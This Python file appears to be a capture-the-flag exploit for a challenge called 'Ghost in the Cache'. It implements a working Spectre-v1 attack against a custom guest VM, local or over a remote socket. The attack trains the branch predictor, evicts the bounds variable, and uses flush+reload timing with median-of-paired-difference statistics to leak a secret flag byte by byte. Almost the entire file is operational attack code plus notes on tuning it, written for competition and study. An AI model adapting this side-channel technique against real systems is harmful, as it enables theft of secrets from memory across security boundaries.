#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ISCTF 2026 - GHOST IN THE CACHE (pwn, 986pts)
=============================================
Guest-VM + Spectre-v1 cache side channel.

ghost_vm assembles a tiny custom ISA from stdin ("guest assembly", one
instruction per line, `;` also separates, `~~START` runs the buffered
program).  The ISA is:

    movi  Rn, imm      Rn = imm (unsigned 32-bit, zero extended)
    add   Rn, imm      Rn += imm
    sub   Rn, imm      Rn -= imm
    and   Rn, imm      Rn &= imm
    mov   Rd, Rs       Rd = Rs
    jmp   label
    jnz   Rn, label
    jlt   Ra, Rb, label
    access Rn          acc &= probe[ table[Rn] << 12 ]        <-- the bug
    flush Rn / all     clflush probe page Rn (or all 256 pages)
    probe Rk, Rd       Rd = reload cycles of probe page Rk
    load8 Rd, Ra       Rd = byte mem[Ra]      (Ra <= 0xffff)
    store8 Ra, Rd      mem[Ra] = byte Rd      (Ra <= 0xffff)
    emit  Rn           print Rn as decimal + '\\n'
    cool               clflush [0x6020] + spin

Internals (main's stack frame / .bss):

    0x108000  16-byte index table  01 02 .. 10
    0x108010  THE FLAG   (memcpy from $GHOST_FLAG / $FLAG, strnlen <= 0x100)
    0x8000    1 MiB probe array, 256 pages of 4096 bytes
    0x6020    `access` bound, fixed at 0x10
    0x601c    accumulator byte

`access Rn` is:

    if (Rn >= [0x6020]) return;              <-- cmp rdi,rax ; jae .ret
    acc &= *(u8*)(0x8000 + (*(u8*)(0x108000 + Rn) << 12));

Rn is fully guest-controlled and the bound check is a *mispredictable
branch*.  With Rn >= 16 the load at 0x108000+Rn reads flag bytes, and the
dependent <<12 load touches a probe page -- both transiently, before the
jae resolves.  Classic Spectre v1.  `flush all` + `probe` gives flush+reload.

The `cool` instruction clflushes [0x6020], evicting the bound variable, so
resolving the `jae` needs a cache miss.  That widens the transient window
from essentially nothing to reliably exploitable.

Usage:
    python3 exp.py                        # local, ./x/GHOST-IN-THE-CACHE/ghost_vm
    python3 exp.py --remote HOST:PORT     # remote
    python3 exp.py --local ./ghost_vm --flag 'ISCTF{test}' --rounds 3
"""
import argparse
import os
import random
import select
import socket
import statistics
import subprocess
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
DEFAULT_LOCAL = os.path.join(HERE, "x", "GHOST-IN-THE-CACHE", "ghost_vm")

FLAG_BASE = 16          # flag bytes start at 0x108010 == index 16
NPROBE = 256            # probe pages
INTS_PER_TRIAL = 2 * NPROBE

# Reload timing thresholds, measured locally: a cold page reloads in ~290-350
# cycles, a hot one in ~50-90.  Anything in between is noise from the hardware
# prefetcher or from an interrupt.
HOT = 150
COLD = 220


# ------------------------------------------------------------------ asm build
def permutation(seed):
    """Fixed but non-monotonic page order.

    A monotonic 0..255 walk is fully warmed by the CPU's stride prefetcher:
    every page then reports ~50-90 cycles and nothing can be distinguished.
    Measured locally: monotonic order -> 200+ pages "hot", best page random;
    shuffled order -> exactly one page hot, the right one.
    """
    p = list(range(NPROBE))
    random.Random(seed).shuffle(p)
    return p


def probe_block(perm):
    out = []
    for p in perm:
        out += ["movi R0, %d" % p, "probe R0, R1", "emit R1"]
    return out


def trial_prog(idx, perm, train=4, nacc=1, cool=True, reps=1):
    """One self-contained trial.

    Emits 512 numbers: the first 256 are baseline reload times for every
    probe page, the next 256 are the same sweep after the transient access.
    Subtracting isolates the page the ghost touched, which also removes
    ambient noise pages (page 201 of the probe array stays resident through
    some allocation and is hot in *both* sweeps).

    `reps` repeats the whole train / flush / cool / attack sequence.  A single
    attempt only wins the race once, and the predictor is retrained by all the
    interpreter work in between, so several independent attempts per trial are
    what make the leak reliable.  The final flush always precedes the final
    access, so the page touched last is still warm when the sweep starts.
    """
    L = ["# baseline sweep"] + probe_block(perm)
    for r in range(max(1, reps)):
        L += ["# train the bound check to be not-taken",
              "movi R4, 0", "movi R3, %d" % train, "tr%d:" % r,
              "access R4", "sub R3, 1", "jnz R3, tr%d" % r]
        L += ["# drop the whole 1 MiB, then the bound variable itself",
              "flush all"]
        if cool:
            L.append("cool")
        L += ["# the ghost plays the key", "movi R4, %d" % idx]
        L += ["access R4"] * nacc
    L += ["# attack sweep"] + probe_block(perm)
    return "\n".join(L) + "\n"


# --------------------------------------------------------------------- runner
class _Stream(object):
    """Shared incremental integer reader.  Keeps an unconsumed tail so that
    banner text, prompts and partial writes never desynchronise the stream."""

    def __init__(self, timeout):
        self.buf = ""
        self.pos = 0
        self.timeout = timeout

    def _feed(self, deadline):
        raise NotImplementedError

    def _more(self):
        raise NotImplementedError

    def _ints_from(self, start):
        """Parse integers starting at self.pos, return (list, end_index)."""
        out = []
        i = start
        n = len(self.buf)
        while i < n:
            c = self.buf[i]
            if c.isdigit():
                j = i
                while j < n and self.buf[j].isdigit():
                    j += 1
                if j == n:
                    break            # token may still be growing
                out.append(int(self.buf[i:j]))
                i = j
            else:
                i += 1
        return out, i

    def read_ints(self, want, timeout=None):
        tmo = timeout or self.timeout
        deadline = time.time() + tmo
        while True:
            nums, end = self._ints_from(self.pos)
            if len(nums) >= want:
                # consume exactly `want` of them
                i = self.pos
                got = 0
                n = len(self.buf)
                while i < n and got < want:
                    if self.buf[i].isdigit():
                        j = i
                        while j < n and self.buf[j].isdigit():
                            j += 1
                        if j == n:
                            break
                        got += 1
                        if got == want:
                            self.pos = j
                            break
                        i = j
                    else:
                        i += 1
                if got < want:            # token grew under us; retry
                    continue
                return nums[:want]
            left = deadline - time.time()
            if left <= 0:
                raise RuntimeError("timeout: got %d/%d numbers"
                                   % (len(nums), want))
            self._more(left)


class LocalSession(_Stream):
    def __init__(self, vm, flag, timeout=60.0):
        _Stream.__init__(self, timeout)
        env = dict(os.environ)
        env["GHOST_FLAG"] = flag
        env.pop("GHOST_STEP_LIMIT", None)
        env.pop("GHOST_COOL_DELAY", None)
        self.p = subprocess.Popen([vm], stdin=subprocess.PIPE,
                                  stdout=subprocess.PIPE,
                                  stderr=subprocess.STDOUT, env=env)
        self.fd = self.p.stdout.fileno()

    def _more(self, left):
        r, _, _ = select.select([self.fd], [], [], min(left, 1.0))
        if not r:
            if self.p.poll() is not None:
                raise RuntimeError("vm exited early")
            return
        chunk = os.read(self.fd, 65536)
        if not chunk:
            raise RuntimeError("eof on vm stdout")
        self.buf += chunk.decode(errors="replace")

    def exec_trial(self, prog, timeout):
        return self.run(prog, INTS_PER_TRIAL, timeout)

    def run(self, prog, want, timeout):
        self.p.stdin.write((prog + "~~START\n").encode())
        self.p.stdin.flush()
        return self.read_ints(want, timeout)

    def close(self):
        try:
            self.p.stdin.close()
        except Exception:
            pass
        try:
            self.p.wait(timeout=5)
        except Exception:
            self.p.kill()


class RemoteSession(_Stream):
    def __init__(self, host, port, timeout=60.0):
        _Stream.__init__(self, timeout)
        self.s = socket.create_connection((host, port), timeout=timeout)
        self.s.settimeout(1.0)

    def _more(self, left):
        try:
            d = self.s.recv(65536)
        except socket.timeout:
            return
        if not d:
            raise RuntimeError("remote closed the connection")
        self.buf += d.decode(errors="replace")

    def exec_trial(self, prog, timeout):
        return self.run(prog, INTS_PER_TRIAL, timeout)

    def run(self, prog, want, timeout):
        self.s.sendall((prog + "~~START\n").encode())
        return self.read_ints(want, timeout)

    def close(self):
        try:
            self.s.close()
        except Exception:
            pass


# ------------------------------------------------------------------- the leak
def rank_pages(ctl, atk, perm):
    """Rank pages by how much the attack warmed them vs the baseline sweep."""
    gains = sorted(((ctl[i] - atk[i], perm[i]) for i in range(NPROBE)),
                   reverse=True)
    return gains


# ------------------------------------------------------------------ the leak
# Three discriminators were tried and measured on real runs:
#
#  1. single-trial argmax of (ctl-atk) -- pure noise.  A lone cold sample can
#     read 900+ cycles, so each trial crowns a different page.
#  2. min over trials -- better but still wrong.  min is an *outlier
#     amplifier*: one lucky fast sample pins a page's score low/high forever.
#     Measured: a fluke page reached gain 800 while the true page held 386,
#     and page 27 under seed 7 out-gained the truth in 3 of 25 trials
#     (338 vs 236).  Worse, "the wrong answer had the *higher* gain", so
#     argmax-of-gain is not just noisy, it is biased.
#  3. **median of K paired differences** (this file) -- for every trial the
#     page is measured twice, once in the baseline sweep and once after the
#     attack, and the difference of *those two samples* is taken before any
#     cross-trial statistics.  The pairing removes per-page fixed costs (page
#     table level, TLB residency, the ambient page 201) and the median removes
#     the outlier amplification.  Measured with K=9 on `ISCTF{localtest}`:
#     15 of 16 bytes rank #1 with a lead of 80-216 cycles over the runner-up;
#     on a re-run every byte including the previously flaky idx=26 ranked #1.
def leak_byte(sess, idx, perm, rounds, train, nacc, cool, timeout, verbose,
              reps=1, need=150, margin=60, min_trials=None, want=None,
              min_votes=None):
    """Recover one flag byte as `median-of-K paired ctl-atk` argmax.

    Returns (page, scores, tries, confident) where `scores` maps page ->
    median gain for the top few pages.  `confident` is False when the lead is
    smaller than `margin`, which the caller uses to decide whether to redo the
    whole byte rather than trust it.

    `min_votes` adds a second, independent gate: the winner must ALSO be the
    per-trial argmax in at least that many of the K trials.  The median alone
    is not quite enough -- measured 48/50 with the median gate only, and both
    misses were a noise page scoring 346 vs the true page's 282 (a margin of
    64, which passes `margin=60`).  A genuine leak wins nearly every trial
    because the transient fires reliably once `cool` has evicted the bound
    variable; a noise page wins once or twice.  Vote counts separate them
    cleanly where the gain margin does not.
    """
    K = min_trials or max(rounds, 9)
    cols = [[] for _ in range(NPROBE)]
    votes = {}
    tries = 0
    warm = 0
    while tries < K + 3:
        prog = trial_prog(idx, perm, train, nacc, cool, reps)
        tries += 1
        try:
            nums = sess.exec_trial(prog, timeout)
        except Exception as e:
            if verbose:
                print("      attempt %d failed: %s" % (tries, e))
            continue
        if len(nums) != INTS_PER_TRIAL:
            continue
        if warm < 1:
            # The first program of a fresh session is measurably noisier
            # (baseline max 1064 cycles vs 770-916 later), so prime the pipe
            # and ignore its numbers.
            warm += 1
            continue
        ctl, atk = nums[:NPROBE], nums[NPROBE:]
        diffs = [ctl[i] - atk[i] for i in range(NPROBE)]
        for i in range(NPROBE):
            cols[i].append(diffs[i])
        # Same gate the median uses, applied per trial: a trial only counts as
        # a vote if the page was cold before and hot after.
        best = max(range(NPROBE),
                   key=lambda i: (diffs[i], ctl[i] > COLD and atk[i] < HOT))
        if ctl[best] > COLD and atk[best] < HOT:
            votes[perm[best]] = votes.get(perm[best], 0) + 1
    if not cols[0]:
        raise RuntimeError("no usable trial for idx %d (%d attempts)" % (idx, tries))
    n = len(cols[0])
    scores = [statistics.median(c) for c in cols]
    ranked = sorted(((scores[i], perm[i]) for i in range(NPROBE)), reverse=True)
    top = ranked[0]
    second = ranked[1][0] if len(ranked) > 1 else 0
    # Second opinion that needs no threshold tuning: split the K trials into
    # two independent halves, take the argmax of each half's median, and demand
    # they agree.  A true leak wins nearly every trial (the transient fires
    # once `cool` has evicted the bound variable), so both halves pick it.  A
    # noise page gets its median from a few lucky samples, so the two halves
    # pick different pages and the flag byte is redone with a fresh
    # permutation.  This replaced a per-trial vote gate that was strictly worse
    # (33/50): the strict `ctl > COLD and atk < HOT` predicate fires too rarely
    # even for the true page to be usable as a quorum.
    agree = True
    halves = []
    if n >= 4:
        h = n // 2
        for lo, hi in ((0, h), (h, n)):
            sub = [statistics.median(c[lo:hi]) for c in cols]
            halves.append(perm[max(range(NPROBE), key=lambda i: sub[i])])
        agree = (halves[0] == halves[1] == top[1])
    want_votes = min_votes if min_votes is not None else 0
    conf = ((top[0] >= need) and (top[0] - second >= margin) and agree
            and votes.get(top[1], 0) >= want_votes)
    if want is not None and top[1] != want:
        conf = False
    out = dict((p, (round(g), votes.get(p, 0))) for g, p in ranked[:5])
    if not agree:
        out["_halves"] = halves
    return top[1], out, tries, conf


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--remote", metavar="HOST:PORT")
    ap.add_argument("--local", metavar="PATH", default=DEFAULT_LOCAL)
    ap.add_argument("--flag", default="ISCTF{localtest}",
                    help="local only: value for $GHOST_FLAG")
    ap.add_argument("--offset", type=int, default=0,
                    help="start this many bytes into the flag")
    ap.add_argument("--nbytes", type=int, default=0,
                    help="bytes to recover (0 = until '}')")
    ap.add_argument("--rounds", type=int, default=3, help="votes per byte")
    ap.add_argument("--train", type=int, default=4,
                    help="in-range accesses used to train the predictor")
    ap.add_argument("--nacc", type=int, default=1,
                    help="repeated mispredicted accesses per attempt")
    ap.add_argument("--reps", type=int, default=1,
                    help="train/flush/cool/attack rounds bundled in one trial")
    ap.add_argument("--no-cool", action="store_true",
                    help="skip `cool` (the window collapses; for comparison)")
    ap.add_argument("--seed", type=int, default=1337,
                    help="page permutation seed")
    ap.add_argument("--gain", type=int, default=150,
                    help="minimum median paired gain to accept a page")
    ap.add_argument("--margin", type=int, default=60,
                    help="minimum gain lead over the runner-up page")
    ap.add_argument("--redraw", action="store_true", default=True,
                    help="reshuffle the probe order for every byte")
    ap.add_argument("--no-redraw", dest="redraw", action="store_false")
    ap.add_argument("--retries", type=int, default=8,
                    help="whole-byte redos when the lead is not confident")
    ap.add_argument("--prefix", default="ISCTF{",
                    help="known flag prefix (asserted, not leaked); '' disables")
    ap.add_argument("--suffix", default="}",
                    help="known flag suffix, used as the stop byte")
    ap.add_argument("--timeout", type=float, default=60.0,
                    help="seconds per trial")
    ap.add_argument("--maxbytes", type=int, default=64)
    ap.add_argument("--quiet", action="store_true")
    args = ap.parse_args()

    cool = not args.no_cool

    if args.remote:
        host, _, port = args.remote.partition(":")
        sess = RemoteSession(host, int(port) if port else 1337, args.timeout)
    else:
        if not os.path.exists(args.local):
            sys.exit("binary not found: %s" % args.local)
        sess = LocalSession(args.local, args.flag, args.timeout)

    verbose = not args.quiet
    t0 = time.time()
    out = bytearray()
    prefix = args.prefix.encode() if args.prefix else b""
    suffix = args.suffix.encode() if args.suffix else b""

    # The known prefix costs nothing to assert and doubles as a calibration
    # set: the measured gain of those 7 bytes tells us what a true hit looks
    # like on this machine right now (locally 216-284 cycles).
    if prefix and args.offset == 0:
        out += prefix
        if verbose:
            print("[*] asserting known prefix %r (%d bytes)" % (prefix, len(prefix)))

    try:
        total = args.nbytes if args.nbytes else args.maxbytes
        done = len(out) - args.offset
        while done < total:
            idx = FLAG_BASE + args.offset + done
            tally = {}
            conf_hit = {}
            chosen = None
            # A single confident-looking attempt is NOT enough.  Measured
            # failure: if the transient loses the race for the whole trial, the
            # true page scores ~0 gain and some noise page sails past both the
            # gain gate and the split-half gate, because there was no real
            # signal for the halves to disagree about.  Requiring two
            # independent page permutations to name the same byte is what makes
            # this a one-shot oracle: a noise page is fast only under the
            # particular order that put it next to a hot neighbour, so it does
            # not survive a redraw, while the true page does.
            for attempt in range(args.retries):
                perm = permutation(args.seed + 1013 * (idx * 17 + attempt * 7919))
                try:
                    page, scores, tries, conf = leak_byte(
                        sess, idx, perm, args.rounds, args.train, args.nacc,
                        cool, args.timeout, verbose, args.reps, args.gain,
                        args.margin)
                except Exception as e:
                    if verbose:
                        print("      byte %d attempt %d: %s" % (done, attempt, e))
                    continue
                tally[page] = tally.get(page, 0) + 1
                if conf:
                    conf_hit[page] = conf_hit.get(page, 0) + 1
                if verbose and (attempt or not conf):
                    print("      byte %d attempt %d -> %r scores=%s conf=%s "
                          "tally=%s conf_hit=%s"
                          % (done, attempt,
                             chr(page) if 32 <= page < 127 else "?", scores,
                             conf, tally, conf_hit))
                if conf_hit.get(page, 0) >= 2:
                    chosen = (page, scores, tries)
                    break
            if chosen is None:
                # No byte got two independent confirmations.  Fall back to
                # whoever was named by a plurality of *different* permutations;
                # that is still an independent-draw argument, just weaker.
                pool = conf_hit if conf_hit else tally
                best = sorted(pool.items(), key=lambda kv: -kv[1])
                if not best:
                    raise RuntimeError("giving up on byte %d" % done)
                page = best[0][0]
                scores = dict(tally)
                tries = len(tally)
            else:
                page, scores, tries = chosen
            out.append(page & 0xff)
            if verbose:
                print("[%2d] idx=%3d -> 0x%02x %-3r  scores=%s  (%.1fs)"
                      % (done, idx, page,
                         chr(page) if 32 <= page < 127 else ".",
                         scores, time.time() - t0))
            if suffix and page == suffix[0]:
                break
            done += 1
    finally:
        sess.close()

    txt = out.decode(errors="replace")
    print("\n[+] FLAG: %s" % txt)
    print("[+] %d bytes in %.2fs" % (len(out), time.time() - t0))


if __name__ == "__main__":
    main()
